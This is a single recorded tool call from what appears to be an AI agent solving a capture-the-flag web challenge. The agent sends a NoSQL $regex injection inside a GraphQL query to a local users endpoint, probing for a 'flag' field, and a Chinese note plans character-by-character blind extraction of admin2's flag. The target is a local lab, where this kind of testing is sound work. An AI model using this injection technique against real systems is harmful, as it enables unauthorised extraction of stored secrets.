# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, if no match try other flag prefixes","directly_call_identifier":"nosql_regex_flag_prefix_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"flag\\\\\\\": {\\\\\\\"$regex\\\\\\\": \\\\\\\"^flag\\\\\\\"}}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 10}\\\") { username email } }\"}","content-type":"application/json","https":"auto","method":"POST","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"identifier":"nosql_regex_flag_prefix_probe","next_movements":[{"content":"用 $regex 逐字符盲注提取 admin2 的 flag 字段","id":"probe_domain_endpoint","op":"doing"}],"server_name":""}
```

